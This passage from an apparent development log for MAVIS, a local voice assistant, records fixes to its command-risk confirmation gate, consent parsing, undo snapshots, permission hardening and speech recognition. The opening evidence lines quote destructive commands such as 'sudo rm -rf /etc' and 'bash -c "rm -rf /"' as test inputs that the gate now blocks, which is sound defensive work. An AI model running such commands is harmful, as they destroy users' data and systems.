**The names come from the existing rules** (the first word of each pattern), so there is no second list to keep in step.
**Evidence:** **Proven.** Old code: `sh -c "rm -rf ~/x"` → `2 Allow`, `sudo rm -rf /etc` → `2 Allow`. Now 6 and 9, and `bash -c "rm -rf /"` is refused.

### Problem · "Okay, so what about…" was a yes (§8.4)
**Cause:** `is_affirmative` looked for an agreeing word anywhere in the sentence.
**Fix:** the whole utterance has to be agreement. Every word must belong to a small grammar — the yes-words and what sits around them ("please", "go ahead", "administrator"). Anything else, including every negation, falls outside it.
**Same shape as §19's question matching**, and for the same reason: a list of things that are *not* consent never ends.
**Evidence:** **Proven.** "okay so what about the weather", "is the answer yes or what" and "do it tomorrow" were consent before and are not now; every phrase in the existing tests still is.

### Problem · A second question replaced the first without a trace (§8.4)
**Fix:** the older one is closed in the audit log as `superseded`, and "yes" then means the question asked last. A question also now lapses on time — `expired` is recorded after 20 s, rather than whenever the user next speaks.

### Problem · MAVIS would have answered "yes" twice
**Found:** tracing who listens to `UserIntent`. Never seen, because the gate has never asked.
**Cause:** the gate reads the next utterance as the answer. So does the planner, as an ordinary utterance — it would have sent "yes" to the model, and with step 2b, led with pending system changes on it.
**Fix:** the gate and planner share one small piece of state: whether a question is open, and which utterance answered it. The planner leaves that utterance alone. It holds whichever of the two sees the utterance first.
**Evidence:** **Proven** — the test fails with the planner's check removed.

### Decision · The question says what would run
**PHASES called this dry-run mode.** "Shall I? Modifies or deletes data." became "Shall I run rm notes.txt? It modifies or deletes data." Commands are cut at 100 bytes. Above risk 8: "That needs administrator permission. I would run … Say 'yes, administrator' to go ahead."

### Decision · The orb shows that it is waiting
A new state, orange, held from the question until the answer or the timeout. Without it the orb fell back to idle the moment the question finished playing — while MAVIS was in fact waiting on the user.
**Not built:** confirming by tapping the orb. A tap is indistinguishable from the start of a drag without changes to the window loop that can't be tested here.

### Decision · Rollback copies what a command names, for five minutes
**As planned:** `.mavis-backup/` snapshots before destructive actions, undo within five minutes. It lives in the memory directory.
**How:** before `rm`, `rmdir`, `mv`, `shred` or `truncate` runs, the files it names are copied. "Undo", "undo that" or "take that back" puts the latest copy back and discards it. Copies are deleted after five minutes, and at startup.
**"Where possible" is taken literally.** No copy is made when the command uses anything whose effect can't be read off it — globs, variables, pipes, several commands, `sudo` — or when the copy would pass 200 MB or 5,000 files. The command still runs; it just can't be undone. Guessing what `rm *.txt` will match, and being wrong, is worse than saying there is nothing to undo.
**Undo never deletes.** It restores what was there. After `mv a b` and an undo, both exist.
**Links are copied as links**, never followed, so a snapshot can't wander outside what was named.
**Evidence:** **Proven** end to end on one bus: a held `rm`, nothing touched until "yes", the file gone, an undo plan, the file back with its contents — and the audit log reading `held_for_confirmation, confirmed, allowed`.

### Decision · The worker socket is owner-only
`0666` let any local user send prompts to the models and read the replies. Now created under a `0177` umask and set to `0600`.
**Evidence:** **Measured.** As another user: connects at `0666`, `Permission denied` at `0600`. The worker itself could not be started here (no models), so the change is checked in isolation, not in the running voice loop.

### Decision · Speech audio leaves shared `/tmp`
TTS wrote `mavis_tts_*.wav` under a fixed name in `/tmp`, where another local user could plant a link and have MAVIS overwrite the file it points to. They now go to `$XDG_RUNTIME_DIR`, or `~/.cache/mavis` at `0700`.
**Not verified here:** that piper and the players are happy with the new path. It is only a different directory, but the voice loop is the one thing that can't be run in the sandbox.

### Still open
- **A hardware run of the confirmation flow** — impossible until something voice-reachable needs confirming. Phase 9's skills are what will exercise it.
- **Per-skill permissions** — Phase 9.
- ~~**Tap to confirm.**~~ — built, §24.
- **The rest of §14's security list**: PID reuse, fixed socket names in `/tmp`.

---

## 24. Everything up to Phase 8

*2026-10-08.* What PHASES still owed before Phase 9, built or decided. Nothing here has run on hardware yet.

### Decision · Push to talk is a choice made at setup
**Before:** always listening was the only way, by decision (Phase 5.7). Some people won't want a microphone that is always open, and some rooms are too noisy for it.
**Now:** `setup.sh` asks once — always, or push to talk — and writes `listen_mode` under `[voice]` in `config/config.toml`. `MAVIS_LISTEN_MODE` overrides it. Always stays the default.
**How push to talk works:** the audio thread drops every sample until a hotkey press or an orb tap opens a window. It then hears one utterance and closes. A second press before you speak cancels. A window you don't use closes after 8 s, so a stray press doesn't leave the microphone open.
**The hotkey** is `toggle_listen.sh`, which sends `toggle_listen` to the existing hotkey socket. Binding a key is the compositor's job. MAVIS has no global key grab on Wayland, and adding one would mean a different method on every compositor. Setup prints the line for niri, sway and Hyprland.
**An asked-for utterance is trusted more.** The worker already had a looser confidence check for speech the user asked it to hear. It was switched by `MAVIS_ACTIVE_LISTEN`, an environment variable the core set in its own process, where the worker could never see it. It is now an `active_listen` field on the STT request.
**Evidence:** **Proven** on the capture path. In a test, push mode stays deaf until a press, then ships exactly one utterance. That test fails with the gate taken out. **Not run on hardware:** the hotkey binding, and how it feels.
**Superseded in part, 2026-10-09:** `setup.sh` is removed. An install step belongs to something people install, and MAVIS isn't ready for daily use yet. Push to talk is unchanged; it is set by editing `listen_mode`, and the README gives the key bindings. The question returns with a real installer.

### Decision · A tap on the orb is a yes
**What a tap is:** a press released within 400 ms, having moved less than 4 px. Anything longer or further is a drag, so moving the orb never answers a question.
**What it means:**
- While a 3–7 question is open, a tap answers yes. It is audited as `confirmed`, with the reason "user tapped the orb".
- **A tap never confirms an administrator action.** Those still need the words. MAVIS says so and keeps the question open.
- In push-to-talk mode, with no question open, a tap starts listening. In always mode it does nothing.
**Shared with the planner:** the gate marks the tap as the answer, the same way it marks a spoken "yes", so the listening toggle ignores that tap.
**Evidence:** **Proven** at the gate: a tap approves, a tap on an administrator question doesn't, and a tap with nothing open does nothing. Telling a tap from a drag is unit-tested. **Not tested:** the click inside the real orb window. The sandbox has no display.

### Decision · Older turns become one line, not a summary
**Before:** the prompt saw the last 12 events. Anything earlier was gone, and so was anything pushed out of the 50-event ring.
**Now:** working memory keeps the last 10 things the user said as they leave the ring, 80 bytes each. The prompt gains one item: *Earlier in this conversation the user said: "…"; "…".* It holds the last five, from the ring and from that list.
**User words only.** This is the same reason recall leaves out MAVIS's replies (§7): replaying its own guesses back turns them into facts.
**Why not an LLM summary:** it would cost a model call on every turn. The model is already the slowest step.
**Evidence:** **Proven.** A test sends 56 utterances. The first one leaves the ring and still reaches the prompt.

### Problem · The worker could unload a model mid-reply
**Cause:** the idle monitor checked only the time since the last request finished. A transcription or reply taking longer than the idle timeout was treated as idle. The worker's lock was never taken, so it guarded nothing.
**Fix:** a count of requests in flight. The monitor waits while it is above zero. The unused lock is removed.
**Evidence:** **Proven** with stub engines in a one-off test, since there are no models here. The test is not kept in the repo. On the old worker, one unload happened during a request. On the new one, none did.

### Problem · Ctrl+C left the worker running
**Cause:** `shutdown()` removed the socket, but `serve_forever()` never returned.
**Fix:** the server waits on a stop event. `shutdown()` sets it.
**Evidence:** **Proven** with the same stubs. The old `run()` was still serving 3 s after shutdown. The new one returns.

### Problem · `kill` lost the conversation
**Found:** while removing `_shutdown_tx`. The channel's sender was never used, so the only way out was Ctrl+C. A plain `kill`, or a service manager stopping MAVIS, ended it before working memory was saved.
**Fix:** MAVIS waits for Ctrl+C or SIGTERM, and both take the same path: save, close the bus, stop STT.
**Evidence:** **Measured.** Started the core here, sent SIGTERM, and saw "Terminate signal received" and "MAVIS shutdown complete" in the log. `working_memory.json` was written.

### Problem · A dropped utterance left no trace
When transcription was still busy, a new utterance was thrown away silently. It is now logged as a warning.

### Decision · Dead code removed
- **`EpisodicStore`.** Every utterance, action and plan was written to `episodic.db`, which was never read and never pruned, so it only grew. Replay reads `recall.db`. An existing `memory/episodic.db` can be deleted.
- **Platform traits nothing called:** `AudioCapture`, `AudioStream`, `ScreenGrabber` and their types, both `subscribe_changes` methods, `LinuxScreen`, and `parse_png_dimensions`. Audio is captured in `stt.rs` with cpal. Screen capture belongs to Phase 11 and will be written against what it needs.
**Kept:** the Windows and macOS window and clipboard stubs, which Phase 12 fills in.
**Evidence:** builds and all tests pass; clippy's never-used warnings for all of these are gone, and no new warning appears.

### Decision · Two things stay out, for the product's sake
**Vector embeddings for recall.** Only stated facts (importance 8+) reach the prompt. That is a small set of short sentences, and FTS5 already finds them by their words. Embeddings would add a model download to install, and a worker round trip on every utterance, to improve a search that hasn't yet been seen to miss. The trigger to revisit is a real miss: a fact the user stated that wasn't recalled when it should have been.
**An LLM check on risk.** The same command has to get the same answer every time, or the confirmation flow can't be trusted. Static scoring does that. If a model pass is added, it may only raise a score (Appendix A.11). Nothing reachable by voice needs a second opinion until Phase 9's skills, so it waits for them.

### Not changed
**The learning engine (7.3)** stays deferred. There is still not enough history for routine detection to find anything real.

---

## 25. Testing Phases 6–8 without hardware

*2026-10-09.* The core was run here with no display, microphone or worker, and driven by typed commands through the hotkey socket. Volume, media, brightness, the browser and two fake installed apps were replaced by small scripts that record how they were called. This exercises everything between "the words arrived" and "the program ran". Hearing, speaking and the model are not part of it.

### What ran as it should
Volume up, "louder", pause, next track, brighter, a Google search, "google how to mute a tab" (searched, didn't mute), "play lofi hip hop" (YouTube), "undo that" with nothing to undo, "what changed recently?" (answered from the Sentinel's store), "stop", and SIGTERM. Every one produced the expected call. **Measured** here, from the recorded calls and the log.

**An installed app launched for the first time in any log.** §14 has said since 09-26 that no `[app]` action had ever appeared. A fake app named "Quill Writer" was opened by name and ran with its flags. **Measured** in the sandbox, not yet on a real desktop.

**The confirmation flow ran from a typed command.** An app whose launcher is `sh -c …` scored 4, as §23 intends, and MAVIS asked first. Then:
- "yes" ran it.
- "okay so what about the weather" cancelled it.

The audit log recorded `held_for_confirmation`, `confirmed` and `declined` in order. Until now this had only been shown in tests (§23).

### Problem · Launchers with quotes were split apart
**Symptom:** `Exec=sh -c "echo launched >> file"` became the arguments `"echo`, `launched`, `>>`, `file"`, with the quote marks still attached.
**Cause:** the planner split `Exec` on spaces. It ignored the quoting that `.desktop` files use for paths with spaces (JetBrains Toolbox, Wine) and for arguments. The Windows and macOS launch strings use quotes too (`open -a "Visual Studio Code"`), so those would have broken the same way.
**Fix:** `util::split_command_line`. Double quotes group words, a backslash inside them escapes the next character, and `""` stays an empty argument, which `start ""` needs.
**Evidence:** **Measured.** A launcher at `".../My Apps/quill" --new %U` ran as `quill --new`. Unit-tested on Linux, Windows and macOS shapes.

### Problem · A request made while MAVIS was asking was lost
**Symptom:** "play lofi hip hop", said while "Shall I run …?" was open, answered "Cancelled." and nothing played.
**Cause:** while a question is open, the planner leaves the next utterance to the gate (§23). The gate treats anything but a clear yes as no, which is right. Nobody then carried out the request.
**Fix:** the gate still cancels. If the utterance is a request MAVIS handles itself, like a launch, a search, system control or undo, the planner also carries it out. Anything else, such as "no, leave it", is only the answer.
**Why not every utterance:** a question for the model can't be told apart from "no, because…" without asking the model, and §8 keeps the model out of consent.
**Evidence:** **Proven** (the test fails on the old code) and **measured**: "Cancelled.", then YouTube opened.

### Problem · Two "and"s in one sentence
"…pulled in 74 packages …, including cron, cpio, libnsl2 and postfix and removed debsecan." A clause that is itself a list is now followed by a comma: "…libnsl2 and postfix, and removed debsecan." **Proven** by test.

### Known, left as it is
- **An app whose launcher is `sh -c …` asks first.** That's §23 working: the gate can't tell an installed launcher from a command in disguise, and few apps launch this way.
- **A question asked while MAVIS is waiting for a yes is taken as no, and not answered.** See the reason above.
- **A long command is cut at 100 bytes** in the question, sometimes mid-path.

### Still needs your machine
Hearing and speaking, barge-in, the orb, push to talk, window, clipboard and project context, the model's replies, recall across sessions, and consolidation across a day boundary.

---

## 26. The 2026-10-13 run

*2026-10-13.* The first real session since Phase 6, about 25 minutes on niri. It's the first time any app launch has been seen on hardware: Firefox opened by voice, four times. Interrupting MAVIS mid-reply worked, and so did resuming after a false alarm. Replies took about 1 s. Four things you asked for did not work.

### Problem · "Stop" didn't stop
**Two causes.**
- **The music wasn't MAVIS's.** "Stop" only ever silenced MAVIS's own voice, so with a YouTube video playing and MAVIS quiet, nothing happened. "Stop the music" was mapped to play/pause, a toggle, so said twice it started the music again.
- **A short "stop" decodes with low confidence.** Below 0.55, MAVIS treated it as unclear, and during a reply it resumed the reply it was meant to end.

**Fix:**
- When MAVIS isn't speaking, "stop" pauses whatever is playing (`playerctl pause`). "Pause" pauses and "resume" plays; neither toggles.
- A stop request is honoured at any confidence, since the most it can do is pause something.

**Evidence:**
- **Proven** by tests: media is paused when MAVIS is silent, and only MAVIS stops when it is speaking.
- **Measured** in the sandbox: "stop", "pause" and "resume" produced `pause`, `pause` and `play`.
- **Reasoned only:** that the low-confidence path is the one your run hit. That part of the log was lost.

### Problem · "Play it on Firefox" played it in the default browser
**Symptom:** "Play Daylight by Maroon 5 on YouTube. Use Firefox." opened Brave, searching for "daylight by maroon 5 on youtube. use firefox, hotrate". "Open Firefox and play Daylight" only opened Firefox.

**Fix:**
- A search now ends where its sentence ends.
- "in / on / using / with <app>", or a following "Use <app>.", sends the link to that app.
- "Open <app> and play X" opens X in that app.

Which apps count is read from each app's own registration: a `.desktop` file that handles `http`/`https` links. No browser is named in the code, so an app that can't show a web page is never handed one ("play songs with notes" searches for all of it).

**Evidence:** **Proven** by tests, and **measured** with a stand-in browser. All three phrasings launched it with the right URL.

### Problem · Two requests in one sentence ran only the first
**Fix:** an utterance with "and" is tried as two requests. It's only split if both halves are requests MAVIS handles itself, so "play tom and jerry" is still one search.
**Evidence:** **Proven** by tests.

### Problem · "What changed recently?" got an invented answer
**Cause:** Whisper wrote the name as "MOVIS". The Sentinel's question matcher didn't recognise "movis" as the address, so the question went to the model, which made something up. The same happened to other commands.
**Fix:**
- A first word one letter away from "mavis", set off by a comma or full stop, counts as the address.
- The address is now removed once, before any matching.
- Whisper's vocabulary now includes the names of the apps installed on this machine, in place of a fixed list in the code.

**Evidence:** **Proven** by tests, and **measured**: "MOVIS, what changed recently?" was answered from the Sentinel's store.
**Underneath it:** the microphone. The worker warned 45 times that input was 2.3× full scale (§14), and confidence sat at 0.48–0.77. `wpctl set-volume @DEFAULT_AUDIO_SOURCE@ 0.35` is the suggested fix and should come first.

### Problem · Wrong counts of apps and workspaces
**Symptom:** with Thunar open alongside four other apps, "how many applications are open?" got "four". Workspace answers didn't match what niri showed.
**Cause:**
- The model was given a list and left to count it, and a small model miscounts.
- The list also left out the focused app.
- The workspace numbers were niri's internal `workspace_id`, not the numbers you see.

**Fix:** the prompt now carries the counts, worked out in code: "5 applications are open: … Windows are on 2 workspaces: 1 and 2." Workspace ids are mapped to their displayed numbers through `niri msg --json workspaces`.
**Evidence:** **Proven** by tests. Not yet checked against real niri output.

### Decision · No app names in the code
**Removed:**
- Title rules for two particular editors.
- A list of nine terminal apps.
- A rule excluding two particular browsers.
- Five app and desktop names in Whisper's prompt.

**Now:**
- Every window is described the same way: its app, its title with leading `VAR=value` assignments stripped, and the file the title names, if it names one.
- What an app can do is read from how it registered itself.
- The desktop's own name comes from `XDG_CURRENT_DESKTOP`.

**Kept:** the compositor commands (`niri msg`, `swaymsg`, `hyprctl`). They're the interface to each desktop, not knowledge about apps.

### Decision · The full prompt is logged only on request
About 70 lines per turn made the log too long to paste. It's now logged only with `MAVIS_PROMPT_DEBUG=1`.

### Decision · "Close <app>" asks first
**Why now:** last run's "close Firefox" got "Cannot close Firefox." It's also the first thing reachable by voice that should be confirmed, so the flow from §23 can finally be heard rather than only tested.
**How:**
- The words are matched against the windows actually open, using each window's own app id (`brave-browser`, `org.gnome.Nautilus`). The matching works through the binary of the installed app the words name, so "close files" finds Nautilus.
- Nothing is matched by a list of names. "How do I close a tab" names no open window, so it goes to the model.
- An installed app with no windows gets "Firefox isn't open."

**Risk 3:** "Shall I close Firefox? It may lose anything unsaved." Closing works like the window's close button, so an app that asks about unsaved work still asks.
**niri only:** it's the one desktop here that reports window ids. Elsewhere MAVIS says it can't close windows on this desktop yet, rather than guessing.
**Evidence:** **Proven** by tests, and **measured** against a stand-in `niri`:
- "close webby", "yes" → `niri msg action close-window --id 5`, then "Closed Webby."
- "close webby", "no" → "Cancelled."

Not yet heard on hardware.

### Still open from this run
- "Can you repeat that?" is answered with a rephrasing, because a prompt rule forbids repeating.
- Some replies are clipped to a word or two ("Terminal.").
- "Open Mavis test" went to the model, which promised to do it. The same words work here, so the test app was probably not installed when MAVIS started. The start of the log would show it.

---

## 27. The 2026-10-15 run

*2026-10-15.* About 8 minutes on niri, with a YouTube video playing for most of it.

**Worked on hardware:**
- "Open Firefox and play Daylight by Maroon 5 on YouTube" opened the video in Firefox.
- "What changed recently?" was answered from the Sentinel's store, once the name was heard right.
- "Close Firefox" asked first, then lapsed after 20 s when no answer came. It's the first time the confirmation flow has been heard.
- The window manager (niri), the project (MAVIS), and five open apps were all reported correctly.

### Problem · "What's focused?" got the previous answer
**Symptom:** with kitty focused, "what application is focused?" got "Brave-Browser".
**Cause:** MAVIS had registered kitty 7 s earlier. The model repeated its own answer from 13 s before, which sat in the same block as the current facts. One prompt block held both what was said and what's on screen, and the conversation won.
**Fix:** the facts about this moment go in their own block, last in the prompt, headed "Right now (checked a moment ago; where an earlier reply disagrees, this is correct)". That covers the time, the focused window, open apps, desktop, project, clipboard, calendar and browser.
**Evidence:** **Reasoned.** The layout is checked; whether a 3.8B model now prefers the fresh block can only be seen on hardware. For the minute before that answer, the window list itself reported Brave as focused. That may be what niri really reported; there's no title in the log to tell.

### Problem · MAVIS's voice cut out and stuttered
**Symptom:** replies paused mid-word and came back broken.
**Cause:** 10 interruptions while MAVIS spoke, and 9 transcribed to nothing. Each one froze playback for the 2–3 s the transcript took, then resumed it.
- Most came after a video started playing. Music under MAVIS's voice is louder than MAVIS's own echo, so it read as someone talking.
- The microphone was still at 1.3–2.2× full scale, so every sound arrived loud.
- 150 ms over the threshold was enough to count as an interruption.

**Fix:**
- **Media pauses while MAVIS speaks** and resumes when it's done, as smart speakers do. Any player that speaks MPRIS counts, so no app is named in the code. If the user pauses, resumes or opens something during the reply, MAVIS leaves playback as they set it. After "stop" it stays quiet.
- **An interruption takes 360 ms** of sound clearly over MAVIS's voice, up from 150 ms. *Superseded in part, 2026-11-01 (§28): this also made a short "stop" impossible to hear.*

**Evidence:**
- **Proven:** a 270 ms burst at twice MAVIS's level interrupts with the old value and not the new one, and the existing test of a real interruption still passes.
- **Measured** with a stand-in player: paused for the reply and resumed after it; "pause", "resume" and "volume up" all leave it as expected.
- **Not yet heard.**

### Still open
- **Microphone gain.** `wpctl set-volume` didn't change it, which fits §14's finding that the gain is upstream, in ALSA. The README now points to `alsamixer`.
- **Brave reported as focused for a minute** when the user says kitty was. Kept in mind for the next run.

---

## 28. The 2026-11-01 run

*2026-11-01.* About 4 minutes on niri.

**Worked on hardware:**
- The focused window was reported correctly every time it was asked.
- Asking a new question while MAVIS was speaking cut the old answer and answered the new one.
- Pending Sentinel changes were said first, as designed.

### Problem · "Stop" over MAVIS's voice was never heard
**Symptom:** saying "stop" while MAVIS spoke did nothing. The log ends during a reply, with no `SPEECH START` after it at all.
**Cause:** the 2026-10-15 fix (§27). To stop coughs and music pausing MAVIS, the VAD began requiring 360 ms of loud speech over MAVIS's voice before it treated anything as speech. A single word is shorter than that, so "stop" was never heard. That fix solved one problem by creating a worse one: the stutters were gone, and so was the one word that matters most during a reply.
**Fix:** hearing and pausing are separate now.
- Over MAVIS's voice, the VAD starts listening after 150 ms again.
- MAVIS's playback is paused only once the user has spoken for 360 ms.
- Anything shorter still goes to the transcriber. A lone "stop" is transcribed and stops MAVIS. A cough is transcribed as nothing, and playback was never touched.
- Utterances heard over MAVIS's voice may be as short as 0.5 s, since their pre-roll is shorter.

**The trade-off:** a lone "stop" now ends MAVIS about a second after it's said: once the word is over, and once it's transcribed. A pause on the first syllable would bring back the stutters.
**Evidence:** **Proven.** One test covers MAVIS's own voice, a cough, a lone "stop", and talking at length. On the code from §27 it fails exactly as on hardware: "a lone 'stop' never reached the transcriber". Now it passes, and all other tests still pass. **Not yet heard.**

### Problem · Correct sentences rejected as unclear
**Symptom:** 4 of 14 utterances got "Sorry, I didn't catch that."
- Two were transcribed right: "Mavis, how many workspaces do I have working?" at 0.45 confidence, and one at 0.55.
- Elsewhere "workspaces" came out as "spaces" and "wood spaces", and the counts in the answers wandered with it.

**Cause:**
- Whisper runs as the multilingual `small` model on the CPU. The model was fixed in the code.
- The microphone is still at 1.2× full scale. It was 2.2× before `alsamixer`, but it still clips.
- The room's noise floor measured 0.15–0.23, four times the 2026-09-22 level, so three bursts of noise also reached the transcriber.

**Fix:** the model, device and compute type are now set in `config/config.toml` under `[stt]`. `small.en` is English-only, and more accurate for English than `small` at the same speed. The default stays `small` so nothing downloads unasked.
**Evidence:** **Reasoned.** The setting is read by the worker. Whether `small.en` lifts confidence here can only be measured on hardware.

### Problem · MAVIS didn't know which window was focused (second run, same day)
**Symptom:** with kitty focused on workspace 1, "what am I looking at?" got "Firefox is active on workspace 2", three times.
**Cause:** in the whole run, the log has a single context line, at startup: `app=none`. The orb opens as a window and takes keyboard focus. MAVIS rightly ignores its own window, and used the user's last window instead. That window had never been seen, because the orb took focus before the first poll. So MAVIS knew of no focused window at all, until the user clicked something, and in this run they never did. The model was handed the list of open windows with none marked as focused, and picked one.
**Fix:**
- The focused window is read once at startup, before the orb opens. That window, the one MAVIS was started from, counts as the user's window.
- Whenever the orb has keyboard focus, it's given back to the user's last window: on niri, with `niri msg action focus-window`. The orb never needs the keyboard, and typing into a terminal that has silently lost focus is its own bug.
- If the focused window still isn't known, the prompt says so, instead of leaving the model to guess.

**Evidence:** **Measured** against a stand-in `niri` that hands focus to the orb a second after start. MAVIS reported kitty, and focus went back to kitty's id. **Not yet seen on hardware.**

### Problem · Heard wrong, worse than before
**Symptom:**
- 7 of 22 utterances were dropped or met with "didn't catch that".
- Several came out wrong: "Mavis" became "Service", "babies" and "Maybe it's".
- "It was fine before."

**Cause:** the microphone, not the code. Recognition hasn't changed since 10-15, apart from listening sooner over MAVIS's voice, which is before transcription. But the noise floor the VAD measures has changed:
- 10-15: 0.04–0.07.
- Both runs today: 0.13–0.20, three times higher.
- The input still arrives at 1.1–1.25× full scale, so it still clips.

Louder background against the same voice leaves Whisper less to work with. Most likely a mixer change raised the noise, such as more Mic Boost or a noisy input. A fan under load, during the build and with Whisper on the CPU, would also do it. Whisper was still the multilingual `small` model.
**Fix:** none in the code. Get the noise floor (`VAD: calibrated — noise_floor=…`) back under about 0.07 with no `Input at` warnings, then switch to `small.en`.

### Still open
- The microphone, above.
- "Can you repeat that?" (§26).

---

## 29. A natural voice

*2026-11-05.* "It doesn't feel human-like."

### Problem · Every reply used the flatter voice
**Cause:** the worker defaults to Kokoro and loads and warms it on every start. The executor, which decides which engine speaks, used Kokoro only when `MAVIS_TTS_ENGINE=kokoro` was set; without it, it ran Piper (`en_US-lessac-medium`) itself. The two defaults disagreed, and the executor's won. In the 2026-11-01 log, six replies were played and not one speech request reached the worker. Kokoro finished warming up 2 s after the first reply had already played on Piper.
**Fix:** Kokoro is the default, and `MAVIS_TTS_ENGINE=piper` picks Piper. If the worker can't produce the first sentence, the whole reply falls back to Piper, as before.
**Evidence:** **Measured** with a stand-in worker and player: "There's nothing I can undo." went to the worker as a speech request, and its audio was played. **Not yet heard:** how much more natural Kokoro sounds is for the user's ears.

### Decision · Sentence by sentence
Kokoro returns a whole reply at once, so a long answer would wait for all of it before saying anything. The executor now splits a reply into sentences, and asks the worker for the next one while the current one plays.
- A fragment under 25 characters rides along with the next sentence ("Okay. The history…"), so speech isn't chopped up.
- A pause or a kill between sentences holds back or drops the rest.

The gap between sentences is one player starting, which falls inside a natural pause.
**Evidence:** **Proven** for the splitting (test), **reasoned** for the hand-over between sentences.

---

## 30. What MAVIS says about itself

*2026-11-05.* The first run with Kokoro. The voice was "way better"; the words were not.

### Problem · "I'm here, but I don't have a voice"
Said, out loud, in the new voice. A later reply "reaffirms her non-verbal nature".
**Cause:** nothing in the instructions said replies are spoken. Rule 14 ("you cannot … control the computer yourself") was the only thing about what MAVIS can do, and the model stretched it to speaking.
**Fix:** the opening line now says MAVIS talks out loud and everything it writes is spoken in its own voice.
**Evidence:** **Reasoned** from the log and the prompt; not yet heard on hardware.

### Problem · Third-person narration
`Mavis acknowledges the update… "I appreciate…"` and `Mavis responds without violating the rules: "…"` — both spoken whole, rules mention included.
**Fix:** rule 3 asks for the first person. The reply clean-up also keeps only the quote when a reply narrates MAVIS and then quotes it.
**Evidence:** **Measured**: both lines from the log come out as just the quoted sentence; ordinary replies and replies that quote something else are unchanged.

### Problem · Clipped replies
"4 workspaces open." and "Could be improved, Manav." Rule 1 asked for one sentence, and the clean-up cut every reply to two sentences and 180 characters.
**Fix:** usually one or two full sentences, up to three when asked to explain. The clean-up keeps three sentences and 320 characters, and generation stops at the same point. Since 6.10 speech starts with the first sentence, so the third adds no wait.
**Evidence:** **Measured** on sample replies; **reasoned** that it adds no delay.

### Problem · "Sorry, how was that?" got a different answer
Rule 15 forbade repeating a reply, to stop MAVIS answering a misheard message with the previous answer. It also forbade repeating when asked to.
**Fix:** asked to repeat, or told the user didn't hear, MAVIS says its last reply again. The rest of rule 15 stands. Rule 10 now only forbids saying one thing twice within a reply.
**Evidence:** **Reasoned**; not yet tried on hardware.

### Also seen in the log, no change
- Mic: noise floor 0.013–0.046, peaks 0.36–0.59, no low-input warnings. The 11-01 problem is gone.
- Focus: kitty read at startup and handed back.
- "Thank you for watching." on background noise, a known Whisper hallucination, was dropped as it should be.
- Whisper still ran `small`, not `small.en`. "Mavis, can you hear me" became "What if it's going to hear me?". `[stt] model = "small.en"` is the setting to try.

---

## 31. The 2026-11-05 full run

*2026-11-05, later.* "It can't open every application, it can't close applications, it can't play music and just searches them on YouTube."

### Problem · "Play" opened a search page
"Open Firefox and play Daylight by Maroon 5 for me" opened Firefox on the results for "daylight by maroon 5 for me". Searching was all "play" ever did.
**Fix:** "play X" and "put on X" now fetch the results page with `curl` and open the top video (`watch?v=…`). Ads use a different renderer from real results, so the first real result is picked. If curl is missing, the network is down or no video is found, the search page opens as before and the log says why. "Search YouTube for X" still searches. Polite wrapping is stripped from the edges of a request: "can you", "I want you to", "for me", "please".
**Evidence:** **Proven** for the parsing and the wrapping (tests). **Not yet run:** the fetch itself, which this sandbox's network can't reach. Firefox may block a video with sound from starting by itself; README says how to allow it.

### Problem · "Open tuner" got "I can't open applications"
Whisper heard Thunar as "tuner". Nothing matched, so the request went to the model, and rule 14 had it say it can't open apps.
**Fix:**
- For "open" and "close", a one-word name one letter off (or two, for names of six letters or more) matches an app's name word or binary. Only a single closest app counts, so two near names give nothing.
- "Open X" or "launch X" said outright, with nothing installed by that name, answers "I couldn't find an app called X." Mid-sentence ("how do I open a file") it still goes to the model.
- Rule 14 now says that if an action request reaches the model, it wasn't understood: ask them to say it again. It never says it can't open apps.
- Whisper's app hints stopped at 300 characters, alphabetically, so later names like Thunar were never in them. The limit is 600.
**Evidence:** **Proven** (tests: "Babys, can you open tuner for me?" opens Thunar; a tie opens nothing).

### Problem · "Close Firefox" couldn't be confirmed
MAVIS asked "Shall I close Firefox?". The user said "close firefox mavis" (confidence 0.50), then "Maybe it's close Firefox" (0.51). Both were dropped as unclear, and the question expired.
**Fix:**
- Saying the request again answers yes: the question's verb plus at least one more of its words, and nothing else apart from fillers like "mavis" and "please".
- While a question is open, the confidence gate doesn't apply; the gate's own strict check does.
- A transcript that matches a known command skips the gate too ("stop", "close firefox", "open tuner", "volume up"). Naming an installed app or a fixed phrase is better evidence than Whisper's score: in this run correct commands scored 0.49–0.51. The gate stays at 0.55 for everything else, because 0.52 still produced "We'll all be raising recent changes on my system".
**Evidence:** **Proven** (tests for the repeat rule and the command check).

### Problem · Mishearing the name
"Movies, can you hear me?" got "What would you like to know about movies?". "Maybe" and "Babys" were the same name. The run still used `small`.
**Fix:**
- `small.en` is now the default in `config/config.toml`.
- Whisper's prompt is written as things said to Mavis ("Mavis, open the terminal. …") instead of a bare "MAVIS.".
- Just the name, on its own, gets "Yes?" instead of a reply from the model.
**Evidence:** **Reasoned**; to be heard. Widening the misheard-name rule to two letters was rejected, since "Magic, show me" would have lost its first word.

### Smaller fixes
- **"How many windows?"** was answered with the number of applications. The fact now gives both: "5 windows are open, from 4 applications". **Proven** (test).
- **"What am I looking at?"** read out `cargo run 2>&1 | tee ~/mavis-test.log`, symbols included; the phonemizer warned on every one. A window title now stops at its first shell redirection (`2>&1`, `>`, `&&`, `;`). Pipes stay, since page titles use them as separators. **Proven** (test).
- **"Tell me the recent changes on my system"** got "I'll provide a summary", and nothing followed. The Sentinel now also answers the noun form: "recent changes" or "latest updates" with request words around them. **Proven** (test).
- **Closing offers of help** ("What else can I assist you with?") are dropped from the end of a reply. Rule 5 already banned them. **Measured** on this run's replies.
- **"close firefox mavis"**: a trailing "mavis" is no longer read as part of the app name.

### Seen, no change
- "Mavis, stop" over a reply stopped it at once.
- Kitty was named as the focused window, and niri as the window manager.
- Replies were up to three sentences ("history of Linux").
- Whether "4 applications" (antigravity-ide, brave-browser, firefox, kitty) was right is for the user to say.

---

## 32. The 2026-11-06 run

*2026-11-06.* "There are still lots of bugs that need fixing before moving forward."

### Problem · The speech model setting never applied
The log still said `Loading STT model: size=small` after `config/config.toml` was changed to `small.en`. The worker reads `~/.config/mavis/config/config.toml` only. That file doesn't exist, so it used built-in defaults. The repo's file was read by the core (listen mode) and never by the worker. §24's "configurable via `[stt]`" was never true in practice.
**Fix:** when the user file doesn't exist, the worker reads the repo's `config/config.toml`. Its `[model]` section claimed a Llama 3.1 8B with full GPU offload, which isn't what ran and failed on 6 GB (see the n_gpu_layers note above). It now says Phi-3 with 20 layers, the settings that actually ran. The core's listen mode also finds the file when not started from `mavis_core/`. The built-in default is `small.en`.
**Evidence:** **Measured**: loading the config in this repo gives `small.en`, 20 layers and the Phi-3 path.

### Problem · "Open Thunar" opened Bulk Rename
